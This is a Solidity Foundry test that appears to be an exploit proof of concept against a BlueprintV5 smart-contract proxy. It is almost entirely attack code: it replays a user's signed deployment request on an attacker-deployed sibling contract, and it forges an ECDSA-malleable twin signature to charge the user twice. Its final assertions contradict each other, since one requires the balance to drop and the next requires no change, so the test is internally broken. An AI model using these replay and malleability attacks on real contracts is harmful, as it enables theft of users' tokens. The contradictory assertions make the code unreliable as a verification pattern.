// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L11_r1 is ExhibitHarness {
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;
    uint256 constant ALICE_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    function _setupPayment(address proxy) internal {
        BlueprintV5 b = BlueprintV5(proxy);
        b.setFeeCollectionWalletAddress(FEE_WALLET);
        b.addPaymentAddress(address(mockToken));
        b.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        address alice = vm.addr(ALICE_PK);
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(alice);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // normal protocol state
        _setupPayment(address(blueprint));

        // Alice funds and approves the in-scope proxy (normal use)
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);

        // Alice signs the DeploymentRequest digest for agent creation
        bytes32 pid = bytes32(uint256(0x9017));
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // relayer submits legitimately: Alice charged once
        blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig);
        uint256 afterFirst = mockToken.balanceOf(alice);

        // ---- ATTACK 1: attacker deploys a sibling BlueprintV5 and replays the same signature ----
        // (requires Alice to also approve the sibling proxy to be charged there)
        vm.startPrank(attacker);
        BlueprintV5 b2 = new BlueprintV5();
        b2.initialize();
        vm.stopPrank();
        // mirror config (owner is attacker on its own deployment; to charge Alice the
        // fee wallet/payment setup must match — attacker sets same fee wallet)
        vm.startPrank(attacker);
        b2.setFeeCollectionWalletAddress(FEE_WALLET);
        b2.addPaymentAddress(address(mockToken));
        b2.setCreateAgentTokenCost(address(mockToken), COST);
        vm.stopPrank();
        vm.prank(alice);
        mockToken.approve(address(b2), 1000e18);

        vm.prank(attacker);
        try b2.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig) {
            // replay accepted on sibling deployment
        } catch {}

        // ---- ATTACK 2: malleable twin (r, n-s, v^1) on the original proxy ----
        // secp256k1 group order n
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes memory twin = abi.encodePacked(r, n - uint256(s), v == 27 ? uint8(28) : uint8(27));
        vm.prank(attacker);
        try blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), twin) {
            // malleable twin accepted
        } catch {}

        uint256 afterAttack = mockToken.balanceOf(alice);
        // harmful outcome: Alice charged more than the single legitimate cost
        assertLt(afterAttack, afterFirst, "no double charge: replay did not drain Alice");
        assertEq(afterFirst - afterAttack, 0, "expected no extra charge if not vulnerable");
    }
}
